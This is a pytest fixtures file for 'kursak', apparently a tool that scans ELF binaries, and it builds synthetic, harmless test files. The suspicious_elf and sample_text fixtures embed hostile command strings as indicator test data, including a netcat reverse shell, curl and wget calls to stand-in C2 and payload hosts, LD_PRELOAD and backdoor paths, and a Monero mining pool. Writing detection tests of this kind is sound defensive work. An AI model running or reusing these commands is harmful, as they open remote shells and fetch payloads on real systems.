"""Shared pytest fixtures for the kursak test suite.

Fixture philosophy:
- No real malware samples — all binaries are synthetic and harmless.
- ELF fixtures contain valid headers but minimal/empty payloads.
- String fixtures embed known IOC patterns for deterministic testing.
"""

from __future__ import annotations

import struct
from datetime import datetime, timezone
from pathlib import Path

import pytest
from kursak.models.schemas import (
    AnalysisReport,
    FileMetadata,
    HashResult,
    RiskScoreResult,
    Verdict,
)

# ---------------------------------------------------------------------------
# Path helpers
# ---------------------------------------------------------------------------


@pytest.fixture()
def tmp_file(tmp_path: Path):
    """Factory: create a temp file with given content."""

    def _make(name: str, content: bytes | str) -> Path:
        p = tmp_path / name
        if isinstance(content, str):
            p.write_text(content, encoding="utf-8")
        else:
            p.write_bytes(content)
        return p

    return _make


# ---------------------------------------------------------------------------
# Minimal ELF fixtures
# ---------------------------------------------------------------------------


def _build_minimal_elf(
    *,
    elf_class: int = 2,  # 1=32-bit, 2=64-bit
    endian: int = 1,  # 1=LE, 2=BE
    e_type: int = 2,  # 2=EXEC, 3=DYN
    extra_strings: bytes = b"",
    add_symtab_name: bool = False,
    add_upx_string: bool = False,
) -> bytes:
    """Build a minimal valid ELF binary for testing.

    The binary has a valid ELF header + a minimal section header string table.
    It is NOT executable — only parseable enough for analyze_elf().
    """
    bo = "<" if endian == 1 else ">"

    # ELF ident (16 bytes)
    e_ident = b"\x7fELF" + bytes([elf_class, endian, 1]) + b"\x00" * 9

    # String table content
    shstrtab = b"\x00.shstrtab\x00.text\x00"
    if add_symtab_name:
        shstrtab += b".symtab\x00"
    if add_upx_string:
        shstrtab += b"UPX!\x00"

    if elf_class == 2:  # 64-bit
        ehdr_size = 64
        shent_size = 64
        # We'll have 3 sections: NULL + .text + .shstrtab
        num_sections = 3
        shoff = ehdr_size + len(extra_strings)
        sh_total = shent_size * num_sections

        # ELF header (after ident)
        ehdr_rest = struct.pack(
            bo + "HHIQQQIHHHHHH",
            e_type,  # e_type
            0x3E,  # e_machine = x86_64
            1,  # e_version
            0x400000,  # e_entry
            0,  # e_phoff (no program headers)
            shoff + sh_total,  # e_shoff — after section data
            0,  # e_flags
            ehdr_size,  # e_ehsize
            0,
            0,  # e_phentsize, e_phnum
            shent_size,  # e_shentsize
            num_sections,  # e_shnum
            2,  # e_shstrndx (index of .shstrtab)
        )

        # Section data: extra_strings first, then shstrtab
        text_data = extra_strings if extra_strings else b"\xcc" * 32
        text_offset = ehdr_size + len(e_ident)  # approximate
        # We'll place everything linearly
        blob = e_ident + ehdr_rest

        # Pad to shoff
        while len(blob) < shoff:
            blob += b"\x00"
        blob += text_data

        # Now write shstrtab right after
        shstrtab_offset = len(blob)
        blob += shstrtab

        # Section headers at e_shoff
        real_shoff = len(blob)
        # SHT_NULL
        blob += struct.pack(bo + "IIQQQQIIQQ", 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
        # .text (name offset=11 in shstrtab: ".text")
        text_name_off = shstrtab.index(b".text")
        blob += struct.pack(
            bo + "IIQQQQIIQQ",
            text_name_off,  # sh_name
            1,  # sh_type = SHT_PROGBITS
            0x6,  # sh_flags = ALLOC|EXEC
            0x400000,  # sh_addr
            shoff,  # sh_offset
            len(text_data),  # sh_size
            0,
            0,
            16,
            0,
        )
        # .shstrtab
        shstrtab_name_off = shstrtab.index(b".shstrtab")
        blob += struct.pack(
            bo + "IIQQQQIIQQ",
            shstrtab_name_off,
            3,  # sh_type = SHT_STRTAB
            0,
            0,
            shstrtab_offset,
            len(shstrtab),
            0,
            0,
            1,
            0,
        )

        # Fix e_shoff in header
        blob = blob[:40] + struct.pack(bo + "Q", real_shoff) + blob[48:]

    else:  # 32-bit
        ehdr_size = 52
        shent_size = 40
        num_sections = 3
        shoff = ehdr_size

        ehdr_rest = struct.pack(
            bo + "HHIIIIIHHHHHH",
            e_type,
            0x03,
            1,
            0x8048000,
            0,
            0,
            0,
            ehdr_size,
            0,
            0,
            shent_size,
            num_sections,
            2,
        )

        blob = e_ident + ehdr_rest
        text_data = extra_strings if extra_strings else b"\xcc" * 16
        while len(blob) < shoff:
            blob += b"\x00"
        text_offset = len(blob)
        blob += text_data
        shstrtab_offset = len(blob)
        blob += shstrtab

        real_shoff = len(blob)
        # NULL section
        blob += struct.pack(bo + "IIIIIIIIII", 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
        # .text
        text_name_off = shstrtab.index(b".text")
        blob += struct.pack(
            bo + "IIIIIIIIII",
            text_name_off,
            1,
            0x6,
            0x8048000,
            text_offset,
            len(text_data),
            0,
            0,
            16,
            0,
        )
        # .shstrtab
        shstrtab_name_off = shstrtab.index(b".shstrtab")
        blob += struct.pack(
            bo + "IIIIIIIIII",
            shstrtab_name_off,
            3,
            0,
            0,
            shstrtab_offset,
            len(shstrtab),
            0,
            0,
            1,
            0,
        )
        # Fix e_shoff
        blob = blob[:32] + struct.pack(bo + "I", real_shoff) + blob[36:]

    return blob


@pytest.fixture()
def minimal_elf64(tmp_path: Path) -> Path:
    """Minimal valid 64-bit LE ELF."""
    p = tmp_path / "minimal64.elf"
    p.write_bytes(_build_minimal_elf(elf_class=2, endian=1))
    return p


@pytest.fixture()
def minimal_elf32(tmp_path: Path) -> Path:
    """Minimal valid 32-bit LE ELF."""
    p = tmp_path / "minimal32.elf"
    p.write_bytes(_build_minimal_elf(elf_class=1, endian=1))
    return p


@pytest.fixture()
def stripped_elf(tmp_path: Path) -> Path:
    """ELF without .symtab section (stripped)."""
    p = tmp_path / "stripped.elf"
    p.write_bytes(_build_minimal_elf(elf_class=2, add_symtab_name=False))
    return p


@pytest.fixture()
def suspicious_elf(tmp_path: Path) -> Path:
    """ELF with embedded suspicious strings."""
    suspicious = (
        b"\x00system\x00execve\x00socket\x00connect\x00bind\x00listen\x00"
        b"ptrace\x00setuid\x00dlopen\x00mprotect\x00memfd_create\x00"
        b"/etc/crontab\x00/etc/systemd/system/evil.service\x00"
        b"LD_PRELOAD=/tmp/evil.so\x00"
        b"/dev/shm/.hidden\x00/tmp/.backdoor\x00"
        b"/etc/passwd\x00/etc/shadow\x00"
        b"curl http://evil.c2server.xyz/gate\x00"
        b"wget http://malware.top/payload\x00"
        b"bash -c 'nc -e /bin/sh 10.0.0.1 4444'\x00"
        b"xmrig\x00stratum+tcp://pool.monero.hashvault.pro:443\x00"
    )
    p = tmp_path / "suspicious.elf"
    p.write_bytes(_build_minimal_elf(elf_class=2, extra_strings=suspicious))
    return p


@pytest.fixture()
def upx_elf(tmp_path: Path) -> Path:
    """ELF with UPX packing indicator."""
    p = tmp_path / "upx.elf"
    p.write_bytes(_build_minimal_elf(elf_class=2, add_upx_string=True, extra_strings=b"UPX!\x00"))
    return p


# ---------------------------------------------------------------------------
# Dummy file fixtures
# ---------------------------------------------------------------------------


@pytest.fixture()
def dummy_elf(tmp_path: Path) -> Path:
    """Backward-compat: minimal ELF-like file for basic tests."""
    p = tmp_path / "dummy.elf"
    p.write_bytes(
        b"\x7fELF"
        + bytes([2, 1, 1])
        + b"\x00" * 9
        + b"\x02\x00\x3e\x00\x01\x00\x00\x00"
        + b"\x00" * 256
        + b"/etc/crontab\x00system\x00socket\x00/tmp/x\x00"
    )
    return p


@pytest.fixture()
def sample_text(tmp_path: Path) -> Path:
    """Text file with known IOC patterns."""
    p = tmp_path / "sample.txt"
    p.write_text(
        "curl http://evil.example.com/c2\n/etc/systemd/system/x.service\nLD_PRELOAD=/tmp/x.so\n",
        encoding="utf-8",
    )
    return p


@pytest.fixture()
def benign_text(tmp_path: Path) -> Path:
    """Text file with only benign content."""
    p = tmp_path / "benign.txt"
    p.write_text(
        "Hello World\nhttps://www.gnu.org/gethelp/\nVersion 1.0.0\nCopyright 2026 Contributors\n",
        encoding="utf-8",
    )
    return p


@pytest.fixture()
def empty_file(tmp_path: Path) -> Path:
    p = tmp_path / "empty"
    p.write_bytes(b"")
    return p


@pytest.fixture()
def non_elf_file(tmp_path: Path) -> Path:
    p = tmp_path / "script.sh"
    p.write_text("#!/bin/bash\necho hello\n", encoding="utf-8")
    return p


@pytest.fixture()
def large_file_path(tmp_path: Path) -> Path:
    """Create path for a file that would be 'too large'."""
    p = tmp_path / "large.bin"
    p.write_bytes(b"\x00" * 1024)  # small but we test the config check
    return p


@pytest.fixture()
def symlink_file(tmp_path: Path, sample_text: Path) -> Path:
    link = tmp_path / "link_to_sample"
    link.symlink_to(sample_text)
    return link


@pytest.fixture()
def unreadable_file(tmp_path: Path) -> Path:
    p = tmp_path / "noaccess.bin"
    p.write_bytes(b"data")
    p.chmod(0o000)
    yield p
    p.chmod(0o644)  # cleanup


# ---------------------------------------------------------------------------
# Model/report factories
# ---------------------------------------------------------------------------


def _make_file_metadata(**overrides) -> FileMetadata:
    defaults = dict(
        file_name="test.elf",
        file_path="/tmp/test.elf",
        file_size_bytes=4096,
        file_size_human="4.0 KB",
        magic_bytes="7f454c46",
        magic_type="ELF executable/shared object",
        is_elf=True,
    )
    defaults.update(overrides)
    return FileMetadata(**defaults)


def _make_hash_result(**overrides) -> HashResult:
    defaults = dict(
        md5="d41d8cd98f00b204e9800998ecf8427e",
        sha1="da39a3ee5e6b4b0d3255bfef95601890afd80709",
        sha256="e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    )
    defaults.update(overrides)
    return HashResult(**defaults)


def _make_analysis_report(**overrides) -> AnalysisReport:
    defaults = dict(
        report_id="test-0001",
        tool_version="0.2.0-test",
        analyzed_at=datetime(2026, 1, 1, tzinfo=timezone.utc),
        file_metadata=_make_file_metadata(),
        hashes=_make_hash_result(),
        risk_score=RiskScoreResult(score=0, verdict=Verdict.LOW, factors=[]),
    )
    defaults.update(overrides)
    return AnalysisReport(**defaults)


@pytest.fixture()
def analysis_report() -> AnalysisReport:
    return _make_analysis_report()


@pytest.fixture()
def file_metadata() -> FileMetadata:
    return _make_file_metadata()


@pytest.fixture()
def hash_result() -> HashResult:
    return _make_hash_result()
